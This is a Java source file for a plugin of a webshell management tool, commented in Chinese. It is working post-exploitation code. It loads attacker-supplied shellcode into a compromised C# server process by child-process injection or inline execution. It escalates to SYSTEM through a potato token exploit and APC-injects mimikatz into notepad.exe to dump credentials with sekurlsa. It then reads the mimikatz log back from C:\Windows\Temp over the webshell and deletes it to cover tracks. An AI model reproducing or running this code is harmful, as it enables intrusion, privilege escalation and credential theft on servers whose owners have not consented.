package shells.plugins.csharp;

import core.annotation.PluginAnnotation;
import core.shell.ShellEntity;
import core.ui.component.dialog.GOptionPane;
import java.awt.BorderLayout;
import java.awt.Component;
import java.awt.FlowLayout;
import java.awt.event.ActionEvent;
import java.awt.event.ActionListener;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.PrintStream;
import java.lang.reflect.Method;
import java.util.UUID;
import javax.swing.JComboBox;
import javax.swing.JLabel;
import javax.swing.JPanel;
import util.Log;
import util.functions;
import util.http.ReqParameter;

/**
 * C# 内存加载插件。
 *
 * 与原版同一个选项卡，顶部加一行：
 *   加载方式 [注入进程 (子进程注入) / Inline 本地执行 (当前进程)]  执行方式 [线程/回调/内存映射/探针]  Load  Run
 *
 * Run 按加载方式分发：
 *   - 注入进程：调用父类原来的 runButtonClick，行为与原来一致
 *   - Inline：走内置 InlineLoader.Run，在当前 payload 进程内执行
 * Load 保持父类原逻辑（只 include AsmLoader.dll）；InlineLoader.dll 首次 Inline 执行时才 include。
 */
@PluginAnnotation(
        payloadName = "CSharpDynamicPayload",
        Name = "ShellcodeLoader",
        DisplayName = "内存加载"
)
public class ShellcodeLoader extends shells.plugins.generic.ShellcodeLoader {
    private static final String CLASS_NAME = "AsmLoader.Run";
    private static final String INLINE_CLASS_NAME = "InlineLoader.Run";

    private static final String MODE_INJECT = "注入进程 (子进程注入)";
    private static final String MODE_INLINE = "Inline 本地执行 (当前进程)";

    private static final String EXEC_THREAD = "线程 (CreateThread)";
    private static final String EXEC_CALLBACK = "回调 (TimerQueue)";
    private static final String EXEC_MEMMAP = "内存映射 (Section)";
    private static final String EXEC_PROBE = "探针 (环境检测)";

    /** 单次 POST 下发 shellcode 的上限（base64 后约 1.33 倍） */
    private static final int MAX_INLINE_BYTES = 8 * 1024 * 1024;

    private JComboBox modeComboBox;
    private JComboBox execModeComboBox;
    private boolean inlineLoaded;

    @Override
    public boolean load() {
        // 与原始实现一致：只 include AsmLoader.dll（注入进程用）
        if (!this.loadState) {
            try {
                InputStream inputStream = this.getClass().getResourceAsStream("assets/AsmLoader.dll");
                byte[] data = functions.readInputStream(inputStream);
                inputStream.close();
                if (this.payload.include(CLASS_NAME, data)) {
                    this.loadState = true;
                    GOptionPane.showMessageDialog((Component) this.corePanel, (Object) "Load success", (String) "提示", (int) 1);
                } else {
                    GOptionPane.showMessageDialog((Component) this.corePanel, (Object) "Load fail", (String) "提示", (int) 2);
                }
            } catch (Exception e) {
                Log.error(e);
                GOptionPane.showMessageDialog((Component) this.corePanel, (Object) e.getMessage(), (String) "提示", (int) 2);
            }
        }
        return this.loadState;
    }

    @Override
    public String getClassName() {
        return CLASS_NAME;
    }

    @Override
    public byte[] runShellcode(ReqParameter reqParameter, String commandLine, byte[] shellcode, int readWaitTime) {
        return shells.plugins.generic.ShellcodeLoaderCompat.runShellcode(
                this, this.shellEntity, this.payload, reqParameter, commandLine, shellcode, readWaitTime);
    }

    @Override
    public void init(ShellEntity shellEntity) {
        super.init(shellEntity);
        if (this.tabbedPane == null || this.shellcodeLoaderPanel == null) {
            return;
        }
        this.modeComboBox = new JComboBox(new Object[]{MODE_INJECT, MODE_INLINE});
        this.modeComboBox.setToolTipText("Inline 模式不注入子进程，shellcode 在 C# payload 进程内直接执行；ExitProcess 类载荷会结束当前工作进程");
        this.execModeComboBox = new JComboBox(new Object[]{EXEC_THREAD, EXEC_CALLBACK, EXEC_MEMMAP, EXEC_PROBE});
        this.execModeComboBox.setToolTipText("Inline 模式的执行方式；探针只返回宿主进程环境信息，不执行 shellcode");

        // 单一顶栏：注入目标文件 + Arch + 加载方式 + 执行方式 + Load + Run
        JPanel bar = new JPanel(new FlowLayout(FlowLayout.LEFT, 4, 2));
        bar.add(this.excuteFileLabel);
        bar.add(this.excuteFileTextField);
        bar.add(this.archLabel);
        bar.add(new JLabel("加载方式:"));
        bar.add(this.modeComboBox);
        bar.add(new JLabel("执行方式:"));
        bar.add(this.execModeComboBox);
        bar.add(this.loadButton);
        bar.add(this.runButton);
        this.shellcodeLoaderPanel.removeAll();
        this.shellcodeLoaderPanel.setLayout(new BorderLayout());
        this.shellcodeLoaderPanel.add(bar, BorderLayout.NORTH);
        this.shellcodeLoaderPanel.add(this.shellcodeTextScrollPane, BorderLayout.CENTER);
        this.shellcodeLoaderPanel.revalidate();
        this.shellcodeLoaderPanel.repaint();

        // Run 按钮改为按加载方式分发；注入分支仍调用父类原方法，行为不变
        ActionListener[] runListeners = this.runButton.getActionListeners();
        for (int i = 0; i < runListeners.length; i++) {
            this.runButton.removeActionListener(runListeners[i]);
        }
        this.runButton.addActionListener(new ActionListener() {
            public void actionPerformed(ActionEvent e) {
                onRun();
            }
        });
        this.modeComboBox.addActionListener(new ActionListener() {
            public void actionPerformed(ActionEvent e) {
                updateMode();
            }
        });
        updateMode();
    }

    private boolean isInlineMode() {
        return this.modeComboBox != null && MODE_INLINE.equals(this.modeComboBox.getSelectedItem());
    }

    private void updateMode() {
        this.execModeComboBox.setEnabled(isInlineMode());
    }

    private String getExecMode() {
        Object selected = this.execModeComboBox == null ? null : this.execModeComboBox.getSelectedItem();
        if (EXEC_CALLBACK.equals(selected)) {
            return "callback";
        }
        if (EXEC_MEMMAP.equals(selected)) {
            return "memmap";
        }
        if (EXEC_PROBE.equals(selected)) {
            return "probe";
        }
        return "thread";
    }

    /** Run 按钮：注入走父类原逻辑，Inline 走 InlineLoader.Run */
    private void onRun() {
        if (!isInlineMode()) {
            invokeSuper("runButtonClick");
            return;
        }
        String mode = getExecMode();
        String shellcodeHex = this.shellcodeTextArea == null ? "" : this.shellcodeTextArea.getText().trim();
        if (!"probe".equals(mode) && shellcodeHex.length() == 0) {
            showInlineResult("shellcode hex 为空");
            return;
        }
        try {
            if (!includeInlineLoader()) {
                return;
            }
            byte[] shellcode = "probe".equals(mode) ? new byte[0] : functions.hexToByte(shellcodeHex);
            runInline(mode, shellcode);
        } catch (Throwable e) {
            Log.error(e);
            showInlineResult(String.valueOf(e));
        }
    }

    private boolean includeInlineLoader() {
        if (this.inlineLoaded) {
            return true;
        }
        try {
            InputStream inlineStream = this.getClass().getResourceAsStream("assets/InlineLoader.dll");
            byte[] inlineData = functions.readInputStream(inlineStream);
            inlineStream.close();
            if (this.payload.include(INLINE_CLASS_NAME, inlineData)) {
                this.inlineLoaded = true;
                return true;
            }
            showInlineResult("InlineLoader include fail");
        } catch (Exception e) {
            Log.error(e);
            showInlineResult(String.valueOf(e));
        }
        return false;
    }

    private void showInlineResult(String text) {
        Log.log(text);
        // 结果只有弹窗通道时 MCP/headless 收不到（SUPPRESS_UI 只记日志），
        // 同步写一份到 PE 结果区，plugin_invoke 才能把 Inline 输出带回来。
        if (this.memoryPeTextArea != null) {
            this.memoryPeTextArea.append("\n[Inline] " + text + "\n");
        }
        GOptionPane.showMessageDialog((Component) this.corePanel, (Object) text, (String) "Inline 结果", (int) 1);
    }

    /** Inline：走内置 InlineLoader.Run，mode=thread/callback/memmap/probe；shellcode 直接随参数下发。 */
    private void runInline(String mode, byte[] shellcode) {
        ReqParameter parameter = new ReqParameter();
        parameter.add("type", "local");
        parameter.add("mode", mode);
        parameter.add("readWaitTime", "0");
        String uploadedPath = null;
        if ("probe".equals(mode)) {
            // 探针不需要 shellcode
        } else if (this.shellEntity != null && shellcode.length > this.shellEntity.getOnceBigFileUploadByteNum()) {
            // C# payload 的 bigFileUpload 是写磁盘文件（mem:// 是 Java payload 的能力），
            // 分片传到临时文件，InlineLoader 读入后自行删除。
            uploadedPath = this.payload.getTempDirectory() + "gsl_" + UUID.randomUUID() + ".bin";
            boolean uploaded = shells.plugins.generic.ShellcodeLoaderCompat.uploadBigFile(
                    this.shellEntity, this.payload, uploadedPath, "buf", shellcode);
            if (!uploaded) {
                this.payload.deleteFile(uploadedPath);
                showInlineResult("大文件上传失败: " + uploadedPath);
                return;
            }
            parameter.add("scfile", uploadedPath);
        } else if (shellcode.length > MAX_INLINE_BYTES) {
            showInlineResult("shellcode 过大: " + shellcode.length + " 字节，上限 " + MAX_INLINE_BYTES);
            return;
        } else {
            parameter.add("shellcode", shellcode);
        }
        byte[] result = this.payload.evalFunc(INLINE_CLASS_NAME, "run", parameter);
        if (uploadedPath != null) {
            this.payload.deleteFile(uploadedPath);
        }
        showInlineResult(this.encoding.Decoding(result));
    }

    /**
     * 显式提权执行：以 potato 拿 SYSTEM 令牌起宿主进程并 APC 注入 shellcode。
     *
     * 只给 runPe2CaptureMimikatzLog 用（mimikatz 自带 log 落文件，输出能回收）。
     * 之前这里被写成「全局提权后 runPe2/runShellcode 一律改走 potato」，结果
     * 「内网信息获取」(Pillager/hunter) 和内存加载 Run 全都只拿到 potato 日志：
     * potato 起的宿主 STARTUPINFO 三个标准句柄都是 NULL，程序 stdout 接不回 HTTP。
     *
     * @return potato 返回的日志；未启用全局提权 / 位数不符 / 转换失败时返回 null
     */
    private byte[] runElevatedPe(String args, byte[] pe, int readWait) throws Exception {
        if (!isThToolsElevated() || args == null || pe == null || pe.length == 0) {
            return null;
        }
        com.kichik.pecoff4j.PE peContext = com.kichik.pecoff4j.io.PEParser.parse(new ByteArrayInputStream(pe));
        if (this.payload != null && peContext.is64() != this.payload.isX64()) {
            return null;
        }
        try {
            byte[] shellcode = shells.plugins.generic.PeLoader.peToShellcode(pe, new PrintStream(new ByteArrayOutputStream()));
            if (shellcode != null && shellcode.length > 0) {
                // readWait 只影响 potato 侧读宿主输出的等待；mimikatz 的输出靠 log 文件
                // 另轮询，不需要在请求里干等 15 秒。
                return shells.plugins.csharp.TH_TOOLS.runElevatedShellcode(
                        this.shellEntity, buildHostCommandLine(args), shellcode, Math.max(readWait, 6000));
            }
        } catch (Throwable e) {
            Log.error(e);
        }
        return null;
    }

    /**
     * 起进程注入时回收 mimikatz 输出。
     *
     * TH_TOOLS 提权后 runPe2 会走 potato：以 SYSTEM 起宿主进程 + APC 注入 shellcode。
     * GodPotato 的 STARTUPINFO 三个标准句柄全是 NULL，宿主进程的控制台输出
     * 根本接不回 HTTP 响应——所以「注入成功但看不到 dump」是必然现象，不是注入失败。
     *
     * mimikatz 自带 log 命令，这里在参数前插一条 "log <临时文件>"，注入并退出后
     * 轮询把文件读回来（读后删除）。文件由 SYSTEM 身份写 C:\Windows\Temp。
     *
     * @return 日志内容（UTF-8）；不是提权路径时返回 null，调用方按原逻辑 runPe2
     */
    public byte[] runPe2CaptureMimikatzLog(String args, byte[] pe, int readWait) throws Exception {
        if (!isThToolsElevated() || pe == null || pe.length == 0) {
            return null;
        }
        String logPath = "C:\\Windows\\Temp\\mz_"
                + UUID.randomUUID().toString().replace("-", "").substring(0, 12) + ".log";
        String withLog = "\"log " + logPath + "\" " + ensureMimikatzExit(args);
        byte[] potatoOut = runElevatedPe(withLog, pe, readWait);
        if (potatoOut == null) {
            // 没启用全局提权 / 位数不符 / 转换失败：交回调用方走普通 runPe2
            return null;
        }
        if (spawnFailed(potatoOut)) {
            // 宿主进程根本没起来，日志文件永远不会出现——别再白等 12 秒。
            StringBuilder sb = new StringBuilder(this.encoding.Decoding(potatoOut)).append("\r\n");
            sb.append("[!] 宿主进程未创建（土豆返回拒绝访问/创建失败），不会产生 mimikatz log。\r\n");
            sb.append("    这台目标请改用「进程内反射」模式（无需起进程，约 2 秒出结果）。");
            return sb.toString().getBytes("UTF-8");
        }
        // 12 秒足够 sekurlsa 在 SYSTEM 下写完日志；等 30 秒只会让失败路径更难受。
        byte[] log = waitRemoteLog(logPath, 12000L);
        if (log != null) {
            try {
                this.payload.deleteFile(logPath);
            } catch (Throwable ignored) {
            }
            return log;
        }
        StringBuilder sb = new StringBuilder();
        if (potatoOut != null && potatoOut.length > 0) {
            sb.append(this.encoding.Decoding(potatoOut)).append("\r\n");
        }
        sb.append("[!] 注入后 12 秒内没有回收到 ").append(logPath).append("\r\n");
        sb.append("    宿主进程的 stdout 没有接回 HTTP，只能靠 mimikatz 的 log 命令落文件。\r\n");
        sb.append("    拿不到文件说明 mimikatz 没真正跑起来：宿主未创建 / APC 未触发 /\r\n");
        sb.append("    mimikatz 没执行到 log / 目标禁止写 C:\\Windows\\Temp。\r\n");
        sb.append("    需要直接回显请改用「进程内反射」模式。");
        return sb.toString().getBytes("UTF-8");
    }

    /** 土豆日志里是否明确报了“宿主进程创建失败”（那就没必要再等 log 文件）。 */
    private static boolean spawnFailed(byte[] potatoOut) {
        if (potatoOut == null || potatoOut.length == 0) {
            return false;
        }
        String text;
        try {
            text = new String(potatoOut, "GBK");
        } catch (Exception e) {
            text = new String(potatoOut);
        }
        return text.contains("Cannot create process")
                || text.contains("cannot create process")
                || text.contains("CreateProcessWithTokenW fail")
                || text.contains("CreateProcessAsUser create fail")
                || text.contains("拒绝访问");
    }

    /** 参数里没有 exit 就补一个：mimikatz 只有退出时才会关闭日志文件句柄。 */
    private static String ensureMimikatzExit(String args) {
        String a = args == null ? "" : args.trim();
        if (a.matches("(?is).*(^|\\s)\"?exit\"?(\\s|$).*")) {
            return a;
        }
        return a.isEmpty() ? "\"exit\"" : a + " \"exit\"";
    }

    /**
     * 轮询读日志：文件可能还没建 / mimikatz 还占着写句柄（共享冲突），都会返回错误文本。
     * 完成判据：日志里出现 mimikatz 退出时打印的 "Bye!"，或者内容大小连续 3 次不变。
     */
    private byte[] waitRemoteLog(String path, long timeoutMs) {
        long deadline = System.currentTimeMillis() + timeoutMs;
        byte[] lastGood = null;
        int lastLen = -1;
        int stable = 0;
        while (true) {
            byte[] data = readRemoteFileQuiet(path);
            if (data != null && isMimikatzLog(data)) {
                if (data.length == lastLen) {
                    stable++;
                } else {
                    stable = 0;
                    lastLen = data.length;
                }
                lastGood = data;
                if (containsBye(data) || stable >= 2) {
                    return normalizeLog(data);
                }
            }
            if (System.currentTimeMillis() >= deadline) {
                return lastGood == null ? null : normalizeLog(lastGood);
            }
            try {
                Thread.sleep(1000L);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                return null;
            }
        }
    }

    private static boolean containsBye(byte[] data) {
        try {
            return new String(data, "UTF-8").contains("Bye!")
                    || new String(data, "UTF-16LE").contains("Bye!");
        } catch (Exception e) {
            return false;
        }
    }

    private byte[] readRemoteFileQuiet(String path) {
        try {
            ReqParameter parameter = new ReqParameter();
            parameter.add("fileName", this.encoding.Encoding(path));
            return this.payload.evalFunc((String) null, "readFile", parameter);
        } catch (Throwable e) {
            return null;
        }
    }

    /** 只认真正的 mimikatz 日志，避免把 "path absent" / 共享冲突异常当成结果。 */
    private static boolean isMimikatzLog(byte[] data) {
        if (data == null || data.length < 16) {
            return false;
        }
        try {
            String utf8 = new String(data, "UTF-8");
            if (utf8.contains("mimikatz") || utf8.contains("sekurlsa")) {
                return true;
            }
            String utf16 = new String(data, "UTF-16LE");
            return utf16.contains("mimikatz") || utf16.contains("sekurlsa");
        } catch (Exception e) {
            return false;
        }
    }

    /** mimikatz 日志是 UTF-16LE(BOM)；转成 UTF-8 再交给 UI 的解码。 */
    private static byte[] normalizeLog(byte[] data) {
        try {
            int zeros = 0;
            for (byte b : data) {
                if (b == 0) {
                    zeros++;
                }
            }
            if (zeros > data.length / 4) {
                String s = new String(data, "UTF-16LE");
                if (s.length() > 0 && s.charAt(0) == '\uFEFF') {
                    s = s.substring(1);
                }
                return s.getBytes("UTF-8");
            }
            if (data.length >= 3 && (data[0] & 0xFF) == 0xEF && (data[1] & 0xFF) == 0xBB && (data[2] & 0xFF) == 0xBF) {
                return java.util.Arrays.copyOfRange(data, 3, data.length);
            }
        } catch (Exception ignored) {
        }
        return data;
    }

    private boolean isThToolsElevated() {
        try {
            return this.shellEntity != null && shells.plugins.csharp.TH_TOOLS.isGlobalElevateEnabled(this.shellEntity);
        } catch (Throwable e) {
            return false;
        }
    }

    private String buildHostCommandLine(String args) {
        String host = this.shellEntity == null ? null
                : this.shellEntity.getEnv(shells.plugins.csharp.TH_TOOLS.ENV_TH_TOOLS_EXECUTE_FILE, (String) null);
        if (host == null || host.trim().isEmpty()) {
            host = this.payload != null && this.payload.isX64()
                    ? "C:\\Windows\\System32\\notepad.exe"
                    : "C:\\Windows\\SysWOW64\\notepad.exe";
        }
        String a = args == null ? "" : args.trim();
        return a.isEmpty() ? host : host + " " + a;
    }

    /** 复用父类的私有 runButtonClick（注入分支行为不变） */
    private void invokeSuper(String methodName) {
        try {
            Method m = shells.plugins.generic.ShellcodeLoader.class.getDeclaredMethod(methodName, ActionEvent.class);
            m.setAccessible(true);
            m.invoke(this, new ActionEvent(this.corePanel, ActionEvent.ACTION_PERFORMED, methodName));
        } catch (Throwable e) {
            Log.error(e);
            showInlineResult(String.valueOf(e));
        }
    }
}
